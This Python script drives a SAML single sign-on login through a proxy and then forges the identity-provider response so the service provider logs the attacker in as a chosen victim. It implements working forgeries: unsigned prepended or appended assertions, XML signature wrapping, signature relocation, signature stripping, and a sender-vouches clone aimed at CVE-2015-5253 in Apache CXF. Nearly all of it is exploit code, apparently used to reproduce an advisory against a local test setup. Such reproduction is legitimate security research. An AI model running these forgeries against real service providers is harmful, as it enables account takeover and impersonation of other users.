"""Browser-like SP-initiated SAML login through the Logger proxy, optionally transforming the SAMLResponse
(the attack of an advisory). Usage:
  saml_driver.py --secrets <file> --sp http://localhost:P --login PATH --acs PATH --app PATH [--proxy URL]
                 --save <genuine.xml> --transform none | append V | prepend V | wrap V | unsigned V | relocate | relocate-prepend V
Prints the path of each hop, then one line 'OUTCOME <status> <app path> <body summary>'.
The login credentials are read from the secrets file (not printed). The genuine Response is saved to --save."""
import base64, html, re, sys, urllib.parse
from xml.dom import minidom
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
secrets = dict(l.strip().split('=', 1) for l in open(opt('--secrets')) if '=' in l)
USER, PW = secrets['SAML_USER'], secrets['SAML_PW']
SP, LOGIN, ACS, APP = opt('--sp'), opt('--login'), opt('--acs'), opt('--app')
T = a[a.index('--transform') + 1:]
A, DS = 'urn:oasis:names:tc:SAML:2.0:assertion', 'http://www.w3.org/2000/09/xmldsig#'
P = 'urn:oasis:names:tc:SAML:2.0:protocol'
s = requests.Session()
if opt('--proxy'): s.proxies = {'http': opt('--proxy')}

def follow(url, data=None, hops=12):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        loc = r.headers.get('Location')
        print(f'  {r.status_code} {urllib.parse.urlparse(url).path}')
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url

def ffields(body):
    return {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}

def _forged(gen, victim):
    f = gen.cloneNode(True)
    for sig in [n for n in f.childNodes if n.nodeType == 1 and n.namespaceURI == DS and n.localName == 'Signature']:
        f.removeChild(sig)
    for nid in f.getElementsByTagNameNS(A, 'NameID'): nid.firstChild.data = victim
    for av in f.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild: av.firstChild.data = victim
    f.setAttribute('ID', '_forged_' + re.sub(r'\W', '_', victim))
    return f

def _gen(resp):
    return [n for n in resp.childNodes if n.nodeType == 1 and n.namespaceURI == A and n.localName == 'Assertion'][0]

def append(xml, victim):
    d = minidom.parseString(xml); resp = d.documentElement
    resp.appendChild(_forged(_gen(resp), victim))          # forged, unsigned, AFTER the genuine signed Assertion
    return d.toxml()

def prepend(xml, victim):
    d = minidom.parseString(xml); resp = d.documentElement
    g = _gen(resp)
    resp.insertBefore(_forged(g, victim), g)               # forged, unsigned, BEFORE the genuine one
    return d.toxml()

def wrap(xml, victim):
    # XSW: the forged Assertion carries the genuine Signature whose Reference names a hidden copy of the genuine
    # Assertion placed in samlp:Extensions (the signature then verifies without covering the enclosing element).
    d = minidom.parseString(xml); resp = d.documentElement
    gen = _gen(resp); gid = gen.getAttribute('ID')
    hidden = gen.cloneNode(True)
    for sig in [n for n in hidden.childNodes if n.nodeType == 1 and n.namespaceURI == DS and n.localName == 'Signature']:
        hidden.removeChild(sig)
    forged = gen.cloneNode(True)
    forged.setAttribute('ID', '_evil_' + re.sub(r'\W', '_', victim))
    for nid in forged.getElementsByTagNameNS(A, 'NameID'): nid.firstChild.data = victim
    for av in forged.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild: av.firstChild.data = victim
    ext = d.createElementNS(P, (resp.prefix + ':' if resp.prefix else '') + 'Extensions')
    ext.appendChild(hidden)
    resp.replaceChild(forged, gen)
    resp.insertBefore(ext, forged)
    return d.toxml()

def relocate(xml, victim, forge):
    # Signature relocation: the Signature of the genuine Assertion (Reference = the Assertion ID, its digest unchanged
    # since the enveloped Signature is no longer inside it) is moved to be a child of the Response, after the Issuer.
    # With forge, an unsigned copy of the Assertion naming the victim is placed BEFORE the genuine one.
    d = minidom.parseString(xml); resp = d.documentElement
    gen = _gen(resp)
    sig = [n for n in gen.childNodes if n.nodeType == 1 and n.namespaceURI == DS and n.localName == 'Signature'][0]
    gen.removeChild(sig)
    iss = [n for n in resp.childNodes if n.nodeType == 1 and n.namespaceURI == A and n.localName == 'Issuer']
    anchor = iss[0].nextSibling if iss else resp.firstChild
    resp.insertBefore(sig, anchor)
    if forge:
        resp.insertBefore(_forged(gen, victim), gen)
    return d.toxml()

def prepend_sv(xml, victim):
    # CVE-2015-5253 wrapping: an unsigned sender-vouches clone naming the victim is placed BEFORE the genuine
    # signed bearer assertion. Both pass CXF SAMLProtocolResponseValidator (sender-vouches needs no signature);
    # the genuine bearer assertion supplies the valid subject, and cxf-sso <=3.1.2 returns assertions.get(0).
    d = minidom.parseString(xml); resp = d.documentElement
    g = _gen(resp)
    f = g.cloneNode(True)
    for sig in [n for n in f.childNodes if n.nodeType == 1 and n.namespaceURI == DS and n.localName == 'Signature']:
        f.removeChild(sig)
    for nid in f.getElementsByTagNameNS(A, 'NameID'): nid.firstChild.data = victim
    for av in f.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild: av.firstChild.data = victim
    for sc in f.getElementsByTagNameNS(A, 'SubjectConfirmation'):
        sc.setAttribute('Method', 'urn:oasis:names:tc:SAML:2.0:cm:sender-vouches')
    f.setAttribute('ID', '_sv_' + re.sub(r'\\W', '_', victim))
    resp.insertBefore(f, g)
    return d.toxml()

def unsigned(xml, victim):
    d = minidom.parseString(xml); resp = d.documentElement
    for sig in list(resp.getElementsByTagNameNS(DS, 'Signature')): sig.parentNode.removeChild(sig)
    for nid in resp.getElementsByTagNameNS(A, 'NameID'): nid.firstChild.data = victim
    for av in resp.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild: av.firstChild.data = victim
    return d.toxml()

r, url = follow(SP + LOGIN)
m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
r, url = follow(html.unescape(m.group(1)), {'username': USER, 'password': PW, 'credentialId': ''})
form = ffields(r.text)
if 'SAMLResponse' not in form:
    print('NO SAMLResponse; text:', re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:200]); print('OUTCOME no-response'); sys.exit(2)
raw = base64.b64decode(form['SAMLResponse']).decode()
open(opt('--save'), 'w').write(raw)
victim = T[1] if len(T) > 1 else None
fn = {'append': append, 'prepend': prepend, 'wrap': wrap, 'unsigned': unsigned,
      'prepend-sv': prepend_sv,
      'relocate': lambda x, v: relocate(x, v, False), 'relocate-prepend': lambda x, v: relocate(x, v, True)}.get(T[0])
if fn: form['SAMLResponse'] = base64.b64encode(fn(raw, victim).encode()).decode()
r, url = follow(SP + ACS, form)
o = requests.Session(); o.proxies = s.proxies; o.cookies.update(s.cookies)
for c in o.cookies: c.secure = False
app = o.get(SP + APP, timeout=30)
body = re.sub(r'\s+', ' ', app.text)[:200]
print(f'OUTCOME {app.status_code} {APP} {body}')
